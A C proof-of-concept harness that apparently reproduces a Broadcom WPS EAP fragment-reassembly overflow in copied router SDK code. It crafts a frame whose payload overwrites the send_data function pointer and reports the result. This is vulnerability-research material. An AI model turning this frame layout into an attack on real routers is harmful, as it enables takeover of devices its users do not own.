/*
 * WPSplinter repro — Broadcom WPS EAP fragment reassembly overflow.
 *
 * Struct and the two vulnerable functions are copied verbatim from
 * Broadcom's ap_eap_sm.c / ap_eap_sm.h (the 2013 SDK shipped in GPL
 * router trees, e.g. RMerl/asuswrt-merlin src-rt-6.x.4708).
 * Driver below just feeds a crafted EAP-WPS fragment.
 *
 * Build: gcc -O0 -g repro.c -o repro
 *        gcc -O0 -g -m32 repro.c -o repro32   (matches ARM32 layout)
 */
#include <stdio.h>
#include <string.h>
#include <stdint.h>
#include <stddef.h>

static uint16_t bswap16(uint16_t v) { return (uint16_t)((v << 8) | (v >> 8)); }
#define ntohs bswap16
#define htons bswap16
#define htonl(v) ((uint32_t)(((v) << 24) | (((v) << 8) & 0xff0000) | \
	(((v) >> 8) & 0xff00) | ((v) >> 24)))

#define WPS_EAP_DATA_MAX_LENGTH 2048
#define EAP_WPS_LF_OFFSET 2

typedef struct {
	uint8_t code;
	uint8_t id;
	uint16_t length;
	uint8_t type;
	uint8_t vendorId[3];
	uint32_t vendorType;
	uint8_t opcode;
	uint8_t flags;
} __attribute__((packed)) WpsEapHdr;

/* ---- verbatim from ap_eap_sm.h ---- */
typedef struct {
	char state;
	char sent_msg_id;
	char recv_msg_id;
	unsigned char sta_mac[6];
	unsigned char bssid[6];
	unsigned char eap_id;
	char msg_to_send[WPS_EAP_DATA_MAX_LENGTH];
	int msg_len;
	char frags_received[WPS_EAP_DATA_MAX_LENGTH];
	int total_bytes_to_recv;
	int total_received;
	char *next_frag_to_send;
	int frag_size;
	int ap_m2d_len;
	char *ap_m2d_data;
	int flags;
	char *last_sent;
	int last_sent_len;
	int resent_count;
	unsigned long last_check_time;
	int send_count;
	void *mc_dev;
	char *(*parse_msg)(char *, int, int *);
	unsigned int (*send_data)(char *, uint32_t);
	int eap_frag_threshold;
} EAP_WPS_AP_STATE;

static EAP_WPS_AP_STATE st;

/* ---- verbatim from ap_eap_sm.c ---- */
static int
ap_eap_sm_process_frag(char *eap_msg)
{
	int ret;
	int LF_bytes = 0;
	WpsEapHdr *wpsEapHdr = (WpsEapHdr *)eap_msg;
	uint32_t wps_len = ntohs(wpsEapHdr->length) - sizeof(WpsEapHdr);
	int wps_data_received = st.total_received - sizeof(WpsEapHdr);

	if (st.total_bytes_to_recv < wps_data_received + wps_len) {
		printf("[!] length check rejected: total=%d received=%d wps_len=%d hdr=%zu\n",
			st.total_bytes_to_recv, wps_data_received, (int)wps_len, sizeof(WpsEapHdr));
		return -1;
	}

	if (st.total_received == 0) {
		memcpy(st.frags_received, eap_msg, sizeof(WpsEapHdr));
		st.total_received += sizeof(WpsEapHdr);
		LF_bytes = EAP_WPS_LF_OFFSET;
	}
	memcpy(&st.frags_received[st.total_received],
		eap_msg + sizeof(WpsEapHdr) + LF_bytes, wps_len - LF_bytes);
	st.total_received += wps_len - LF_bytes;

	return 0;
}

static int run_file(const char *path)
{
	static uint8_t buf[8192];
	FILE *f = fopen(path, "rb");
	size_t n;
	WpsEapHdr *h;

	if (!f) { perror("open"); return 1; }
	n = fread(buf, 1, sizeof(buf), f);
	fclose(f);
	if (n < sizeof(WpsEapHdr) + 2) { fprintf(stderr, "short frame\n"); return 1; }

	h = (WpsEapHdr *)buf;
	memset(&st, 0, sizeof(st));
	st.send_data = (unsigned int (*)(char *, uint32_t))0xdeadbeef;
	st.next_frag_to_send = (char *)0x11111111;
	st.total_bytes_to_recv = ntohs(*(uint16_t *)(buf + sizeof(WpsEapHdr)));

	printf("frame %zu bytes, eap_len=%u, opcode=0x%02x flags=0x%02x, declared total=%d\n",
		n, ntohs(h->length), h->opcode, h->flags, st.total_bytes_to_recv);
	printf("host layout: total=0x%zx recvd=0x%zx next=0x%zx frag=0x%zx last=0x%zx send=0x%zx\n",
		offsetof(EAP_WPS_AP_STATE, total_bytes_to_recv) - offsetof(EAP_WPS_AP_STATE, frags_received),
		offsetof(EAP_WPS_AP_STATE, total_received) - offsetof(EAP_WPS_AP_STATE, frags_received),
		offsetof(EAP_WPS_AP_STATE, next_frag_to_send) - offsetof(EAP_WPS_AP_STATE, frags_received),
		offsetof(EAP_WPS_AP_STATE, frag_size) - offsetof(EAP_WPS_AP_STATE, frags_received),
		offsetof(EAP_WPS_AP_STATE, last_sent) - offsetof(EAP_WPS_AP_STATE, frags_received),
		offsetof(EAP_WPS_AP_STATE, send_data) - offsetof(EAP_WPS_AP_STATE, frags_received));
	ap_eap_sm_process_frag((char *)buf);
	printf("send_data = %p  total_received = %d (0x%08x)\n",
		(void *)st.send_data, st.total_received, (unsigned)st.total_received);
	printf("next_frag = %p  frag_size = %d  flags = 0x%x  last_sent = %p\n",
		(void *)st.next_frag_to_send, st.frag_size, st.flags, (void *)st.last_sent);
	return 0;
}

int main(int argc, char **argv)
{
	const size_t field_off = offsetof(EAP_WPS_AP_STATE, send_data)
		- offsetof(EAP_WPS_AP_STATE, frags_received);
	if (argc > 1)
		return run_file(argv[1]);
	/* payload after the LF; process_frag copies it to frags_received[14] */
	const size_t payload = field_off + 4 - sizeof(WpsEapHdr);
	uint8_t frame[16 + 4096];
	WpsEapHdr *h = (WpsEapHdr *)frame;
	uint32_t marker = 0x41414141;

	memset(frame, 0, sizeof(frame));
	memset(&st, 0, sizeof(st));
	st.send_data = (unsigned int (*)(char *, uint32_t))0xdeadbeef;

	printf("sizeof(state)            = %zu\n", sizeof(EAP_WPS_AP_STATE));
	printf("frags_received @         = 0x%zx\n",
		offsetof(EAP_WPS_AP_STATE, frags_received));
	printf("send_data    @           = 0x%zx  (+0x%zx past buffer)\n",
		offsetof(EAP_WPS_AP_STATE, send_data), field_off);
	printf("payload length           = %zu bytes\n", payload);

	h->code = 2;                 /* EAP_CODE_RESPONSE */
	h->id = 1;
	h->type = 254;               /* EAP_TYPE_WPS */
	h->vendorId[0] = 0x00;
	h->vendorId[1] = 0x37;
	h->vendorId[2] = 0x2a;
	h->vendorType = htonl(1);
	h->opcode = 0x04;            /* WPS_MSG */
	h->flags = 0x03;             /* MF | LF */
	h->length = htons(sizeof(WpsEapHdr) + 2 + payload);

	/* LF field: total declared bytes for the whole (fake) message */
	*(uint16_t *)(frame + sizeof(WpsEapHdr)) = htons(0xffff);
	/* marker: payload index field_off - 14 -> frags_received[field_off] */
	*(uint32_t *)(frame + sizeof(WpsEapHdr) + 2 + (field_off - sizeof(WpsEapHdr)))
		= marker;

	/* process_sta_msg reads this from the LF field before calling process_frag */
	st.total_bytes_to_recv = 0xffff;

	printf("before: send_data = %p\n", (void *)st.send_data);
	ap_eap_sm_process_frag((char *)frame);
	printf("after : send_data = %p   total_received = %d\n",
		(void *)st.send_data, st.total_received);

	if ((uintptr_t)st.send_data == marker)
		printf("[+] overflow reached send_data — control of the function pointer\n");
	else
		printf("[-] missed the field\n");
	return 0;
}
